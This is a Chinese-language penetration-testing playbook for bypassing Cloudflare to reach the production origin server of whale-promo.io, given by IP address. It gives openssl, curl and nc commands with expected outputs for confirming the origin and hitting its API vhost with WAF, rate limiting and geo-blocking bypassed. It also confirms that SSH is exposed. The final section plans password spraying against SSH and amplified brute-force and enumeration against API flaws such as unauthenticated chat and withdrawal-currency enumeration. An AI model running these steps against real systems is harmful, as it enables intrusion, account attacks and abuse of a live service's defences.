# Whale 生产源站 207.154.228.239 直连（绕过 Cloudflare）

## 前置条件
- 能访问公网，无需任何凭据/会话。
- 本机若挂系统代理/MITM，**必须 `--noproxy '*'`**，否则请求经代理按 SNI/Host 回到 Cloudflare 边缘，会误判"源站不可直连"。
- 已有一个候选源站 IP（被动 DNS / 子域枚举 / 证书反查 / 历史解析记录得到，非 CF 网段）。

## 步骤 1：确认它是 *.whale-promo.io 的 CF 源站
```bash
echo | openssl s_client -connect 207.154.228.239:443 -servername whale-promo.io 2>/dev/null \
  | openssl x509 -noout -subject -issuer -ext subjectAltName
```
判据：
```
subject=CN = *.whale-promo.io
issuer = C = US, O = "CloudFlare, Inc.", CN = CloudFlare Origin SSL Certificate Authority
X509v3 Subject Alternative Name: DNS:*.whale-promo.io, DNS:whale-promo.io
```
Origin CA 证书只有 CF 源站才持有——这是"该 IP 确为源站"的强判据。
（源站本身配置的是通配符证书，因此也承载 whale.io 等其它 vhost，可用 Host 头逐个试。）

## 步骤 2：直连 443 拿生产 SPA，并与公网边缘比对
```bash
curl --noproxy '*' -sk -D- -o /tmp/origin.html https://207.154.228.239/
curl --noproxy '*' -sk -D- -o /tmp/edge.html   https://whale-promo.io/
ls -l /tmp/origin.html /tmp/edge.html
```
判据：
```
HTTP/1.1 200 OK
Server: nginx/1.27.3
Content-Length: 6495
ETag: "6af207ec-195f"
```
与公网 `https://whale-promo.io` 返回**同为 6495 字节、同 ETag 6af207ec-195f** ⇒ 不是废弃旧站，是现役生产源站。
关键差异：源站响应里**没有 `Server: cloudflare`、没有 `cf-ray`**，说明请求确实落在源站而非 CF 边缘。

## 步骤 3：源站还承载 api 类 vhost（绕过 CF 直击 API 入口）
```bash
curl --noproxy '*' -sk -i -H 'Host: api.whale-promo.io' http://207.154.228.239/
```
判据：
```
HTTP/1.1 301 Moved Permanently
Location: https://api.whale-promo.io/
```
说明源站 nginx 按 Host 分流，`api.whale-promo.io` 的流量可直接打到这里；后续 https 版本用
`curl --noproxy '*' -sk --resolve api.whale-promo.io:443:207.154.228.239 https://api.whale-promo.io/...`
即可在**完全不过 WAF/CDN** 的情况下测 API（速率限制、Bot 管理、地域封禁全部失效）。

## 步骤 4：源站 SSH 管理面暴露
```bash
nc -zv -w3 207.154.228.239 22; nc -w3 207.154.228.239 22 | head -c 64
```
判据：
```
Connection to 207.154.228.239 22 port [tcp/ssh] succeeded!
SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.20
```
即 Web 与 SSH 同机对外开放：CF 只保护了 80/443 的域名入口，管理面直接暴露在公网，可作为口令喷洒/横向起点（注意授权范围与速率）。
另：Ubuntu-3ubuntu13.20 说明是 24.04 LTS 基线。

## 失败时的常见原因
1. **看到 `Server: cloudflare` / 有 `cf-ray`** → 走了代理或 DNS 被劫持回边缘；加 `--noproxy '*'`，直连 IP 不用域名。
2. **返回默认页/不同长度** → 该 IP 是旧源站/邻居 IP，不是现役；用步骤 2 的 ETag+长度双比对确认。
3. **SNI 不写或写错** → 通配符证书只覆盖 `*.whale-promo.io` 与裸域，写成 `whale.io` 时证书不匹配（但 nginx 仍可能按默认 server 返回内容，别据此下结论）。
4. **443 通但 200 是别的站** → 源站是多 vhost，需要换 Host 头；先试裸域、再试 `api.`/`www.`。
5. 只测 80 会漏掉：本次 80 对裸 IP 是 301，真正内容在 443。

## 战果与后续利用面
- CF WAF/CDN/限速/地域封禁对该 IP 完全无效；
- `api.whale-promo.io` 可源站直连，可与 API 层既有结论（鉴权前 schema 泄漏、/withdraw/request 币种枚举、chat 未授权）叠加，排除边缘 429 干扰、放大爆破/枚举速率；
- 22 端口暴露提供口令攻击与入口点候选。
